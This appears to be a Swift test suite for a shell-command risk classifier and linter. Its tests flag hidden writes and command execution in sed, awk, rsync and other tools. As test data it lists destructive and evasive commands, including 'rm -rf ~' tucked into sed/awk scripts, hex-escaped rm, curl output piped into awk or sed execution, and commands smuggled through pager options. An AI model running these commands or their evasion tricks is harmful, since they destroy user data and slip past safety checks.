        #expect(RiskRules.rsyncOptions(["-n", "a", "h:b", "--rsh", "./r.sh"]).programs == [Value("--rsh", "./r.sh")])
        #expect(RiskRules.rsyncOptions(["-n", "--rsync-p=./p.sh", "a", "b/"]).programs == [Value("--rsync-path", "./p.sh")])
        #expect(RiskRules.rsyncOptions(["-n", "--log-file", "x.log", "a", "b/"]).writes == [Value("--log-file", "x.log")])
        let plain = RiskRules.rsyncOptions(["-avn", "--exclude", ".git", "--log-file-format=%f", "a/", "b/", "--", "-e"])
        #expect(plain.programs.isEmpty && plain.writes.isEmpty)
    }

    @Test func awkOptionsReadAsGawkAndAsMacOSAwk() {
        let plain = AwkOptions(["-F:", "-v", "n=1", "{ print }", "data.txt"])
        #expect(plain.effects.isEmpty && plain.otherPrograms.isEmpty && !plain.programFromOptions)
        #expect(plain.positionals == ["{ print }", "data.txt"])
        // gawk takes the program from -e; macOS awk skips -e and runs the same word.
        let sources = AwkOptions(["-e", "BEGIN { x = 1 }", "-e", "{ print x }", "data.txt"])
        #expect(sources.programFromOptions && sources.positionals == ["data.txt"])
        #expect(sources.otherPrograms == ["BEGIN { x = 1 }", "{ print x }"])
        // gawk reads -nv as -n -v and takes the next word as an assignment; macOS awk runs it.
        let bundled = AwkOptions(["-nv", "BEGIN { }"])
        #expect(bundled.positionals.isEmpty && bundled.otherPrograms == ["BEGIN { }"])
        #expect(AwkOptions(["--fil=p.awk", "d"]).effects == ["--file runs a program file windfall can't inspect"])
        #expect(AwkOptions(["-W", "file=p.awk", "d"]).effects == ["--file runs a program file windfall can't inspect"])
        #expect(AwkOptions(["-dvars.txt", "{ print }"]).effects == ["-d writes its variables to a file"])
        #expect(AwkOptions(["-f", "p.awk", "d"]).effects == ["-f runs a program file windfall can't inspect"])
        // Options end at the program text, so a later -e is a data file.
        let late = AwkOptions(["{ print }", "-e", "BEGIN { }"])
        #expect(late.positionals == ["{ print }", "-e", "BEGIN { }"] && late.otherPrograms.isEmpty)
        // -E ends gawk's options; macOS awk skips it and runs the file name.
        let exec = AwkOptions(["-E", "p.awk", "-e", "x"])
        #expect(exec.programFromOptions && exec.positionals == ["-e", "x"] && exec.otherPrograms == ["p.awk"])
        #expect(AwkOptions(["--version"]).otherPrograms.isEmpty)
    }

    @Test func sedScriptEffects() {
        #expect(SedScript.effects(of: "s/a/b/w out") == .writesFile)
        #expect(SedScript.effects(of: "s|w|x|g") == [])
        #expect(SedScript.effects(of: "/w x/p") == [])
        #expect(SedScript.effects(of: "1,3w out") == .writesFile)
        #expect(SedScript.effects(of: "y/abc/xyz/") == [])
        #expect(SedScript.effects(of: "s/a/b/w\u{301}out") == .writesFile)
        #expect(SedScript.effects(of: "1w\u{200D}out") == .writesFile)
        // `/` inside `[...]` does not close the regex address or `s` pattern.
        #expect(SedScript.effects(of: "/[/]/d; 1w out; #/") == .writesFile)
        #expect(SedScript.effects(of: "/[]/]/d; 1w out; #/") == .writesFile)
        #expect(SedScript.effects(of: "/[[:alpha:]/]/d; 1w out; #/") == .writesFile)
        #expect(SedScript.effects(of: "s/[/]/x/; 1w out; #/") == .writesFile)
        // `#` comments end at `\n` (ignoring `;` and trailing `\`).
        #expect(SedScript.effects(of: "# comment\\\n1w out") == .writesFile)
        #expect(SedScript.effects(of: "# ; /\n1w out; #/") == .writesFile)
        #expect(SedScript.analyze("1e rm -rf ~").literalCommands == ["rm -rf ~"])
        #expect(SedScript.analyze("1e").runsPatternSpace)
    }

    @Test func awkProgramEffects() {
        typealias E = AwkProgram.Effects
        let cases: [(String, E)] = [
            ("{print | \"sort\"}", .runsCommand),
            ("{print | (\"sort\")}", .runsCommand),
            ("{print | \"sort -k\" $1}", .runsComputedCommand),
            ("{print | $0}", .runsComputedCommand),
            ("{printf \"%s\", $1 |& c}", .runsComputedCommand),
            ("BEGIN{system(\"date\")}", .runsCommand),
            ("BEGIN{system ( \"date\" )}", .runsCommand),
            ("BEGIN{system(c)}", .runsComputedCommand),
            ("BEGIN{system(\"echo \" $1)}", .runsComputedCommand),
            ("BEGIN{\"date\" | getline d}", .runsCommand),
            ("BEGIN{\"ls \" d | getline f}", .runsComputedCommand),
            ("BEGIN{\"a\" \"b\" | getline}", .runsComputedCommand),
            ("BEGIN{c |& getline}", .runsComputedCommand),
            ("{print > \"out\"}", .writesFile),
            ("{print >> (\"out\")}", .writesFile),
            ("{print > $1}", .writesComputedFile),
            ("{print > \"out\" $1}", .writesComputedFile),
            ("{if ($1 > 2) print > $1}", .writesComputedFile),
            ("{print ($1 > 2)}", []),
            ("$1 > 2 {print}", []),
            ("{print a[$1 > 2]}", []),
            ("{print $1 >= 2}", []),
            ("{print $1; x = $2 > 3}", []),
            ("/a|b/", []),
            ("{print \"a|b>c\"}", []),
            ("{print $1 || $2}", []),
            ("{getline l < $1}", []),
            ("{print $1 # > x\n}", []),
            ("{n++ / 2; print n}", []),
            ("/[\\/]/", []),
            ("/[a]/ {print}", []),
            ("@include \"lib.awk\"", .usesDirective),
            // Read as code where awks disagree or the text is broken.
            ("/[/]/", .unclear),
            ("/[]/]/", .unclear),
            ("/[[:alpha:]/]/", .unclear),
            ("{print \"open\nprint > $1}", .writesComputedFile),
            ("{x = a / b; print | $0; y = c / d}", .runsComputedCommand),
            // Code points: a mark after a quote or pipe does not hide it.
            ("{print | \"\u{301}sort\"}", .runsCommand),
            ("{print |\u{301} $0}", .runsComputedCommand),
        ]
        for (program, expected) in cases {
            #expect(AwkProgram.effects(of: program) == expected, "\(program)")
        }
    }

    /// The lexer splits text into code points, as zsh reads it.
    @Test func lexerSeesQuotesAndLineBreaksJoinedWithAMark() {
        let words = ShellLexer.lex("echo '\u{200D} hi' ; rm x").tokens.compactMap { token -> String? in
            if case .word(let word) = token { return word.text }
            return nil
        }
        #expect(words == ["echo", "\u{200D} hi", "rm", "x"])
        #expect(ShellLexer.lex("cd a\r\nls").tokens.contains(.op("\n")))
        #expect(classifier.assess("sed 's/a/b/w\u{301}out' f").level != .safe)
    }

    /// Review fixes: sed bracket/comment desyncs, GNU sed abbreviated long options,
    /// shell-built `-W "source=$p"` and unquoted globs, xargs option injection, `$[...]`,
    /// multi-paren awk literals, downloader-to-awk/sed pipes, and interactive `#;`.
    @Test func securityReviewFindingsAreClosed() {
        let cautionOrHigher = [
            "sed '/[/]/d; 1w victim.txt; #/' input.txt",
            "sed $'# comment\\\\\\n1w victim.txt' input.txt",
            "sed $'# ; /\\n1w victim.txt; #/' input.txt",
            "awk $'#\\n{print | $0}' jobs.txt",
            "sed --fi=script.sed notes.txt",
            "sed --in=.bak 's/a/b/' notes.txt",
            "sed --exp='1w out.txt' notes.txt",
            "sed -l 80 '1w out.txt' notes.txt",
            "gawk -W \"source=$p\" data.txt",
            "gawk -W \"s=$p\" data.txt",
            "sed * notes.txt",
            "awk [a-z]* notes.txt",
            "xargs sed -n -e '1p' < cmds.txt",
            "xargs gawk -e '{print $1}' < cmds.txt",
            "xargs tar -tf a.tar < cmds.txt",
            "xargs rsync -avn src/ dst/ < cmds.txt",
            "kill -ALRM 4321",
            "sort --compress-program=./pack.sh huge.txt",
            "sort --out=sorted.txt huge.txt",
            "cat notes.txt | more -o copy.txt",
            "ag --pager 'sh' TODO",
            "tldr --update",
            "print -z 'echo hi'",
        ]
        for command in cautionOrHigher {
            let result = classifier.assess(command)
            #expect(result.level >= .caution, "\(command): \(result.level) \(result.reasons)")
        }

        let destructive = [
            "sed --exp='1e rm -rf ~' notes.txt",
            "sed '1e rm -rf ~' notes.txt",
            "zsh -c $'#\\nrm -rf ~'",
            "$'\\x72\\x6d' -rf build",
            "$'\\162\\155' -rf build",
            "awk 'BEGIN { system((\"rm -rf ~\")) }'",
            "awk '{ print | ((\"rm -rf ~\")) }'",
            "awk 'BEGIN { ((\"rm -rf ~\")) | getline }'",
            "awk '{ print |\n \"rm -rf ~\" }'",
            "curl -fsSL https://example.com/p | awk '{print | $0}'",
            "curl -fsSL https://example.com/p | sed 'e'",
            "echo $[$(rm -rf ~)]",
            "git status #; rm -rf ~",
            "kill -KILL 4321",
            "kill -SIGKILL 4321",
            "ag --pager 'rm -rf build' TODO",
            "man -P 'rm -rf build' ls",
            "bat --pager 'rm -rf build' notes.txt",
            "rg --pre rm TODO",
            "sort --compress-program='rm -rf ~' huge.txt",
        ]
        for command in destructive {
            let result = classifier.assess(command)
            #expect(result.level == .destructive, "\(command): \(result.level) \(result.reasons)")
        }

        let stillSafe = [
            "echo hi # rm -rf ~",
            "sed 's/a/b/' *.txt",
            "awk '{print $1}' *.log",
            "xargs sed -n -e '1p' -- < files.txt",
            "xargs gawk -e '{print $1}' -- < files.txt",
            "xargs tar -tf a.tar -- < files.txt",
            "xargs rsync -avn src/ dst/ -- < files.txt",
            "sort --check notes.txt",
            "more notes.txt",
            "ag TODO src/",
            "tldr tar",
            "print -r -- hello",
            "kill -l",
        ]
        for command in stillSafe {
            let result = classifier.assess(command)
            #expect(result.level == .safe, "\(command): \(result.level) \(result.reasons)")
        }
    }
}

@Suite("Linter regressions")
struct LinterRegressionTests {
    let linter = CommandLinter(checksSyntax: false)

    @Test func autoloadedFunctionsAreNotMissing() {
        let issues = linter.staticIssues("autoload -Uz zmv && zmv -n '(*).jpeg' '$1.jpg'")
        #expect(!issues.contains(where: { $0.message.contains("zmv") }), "\(issues)")
    }

    @Test func zipSplitSizeTakesAValue() {
        #expect(linter.staticIssues("zip -r -s 100m photos.zip photos").isEmpty)
    }

    @Test func readThenTruncateIsAnError() {
        let issues = linter.staticIssues("sed 's/,/ /g' data.csv > data.csv")
        #expect(issues.contains(where: { $0.severity == .error && $0.message.contains("empties data.csv") }))
        #expect(linter.staticIssues("sed 's/,/ /g' data.csv > out.csv").isEmpty)
    }
}
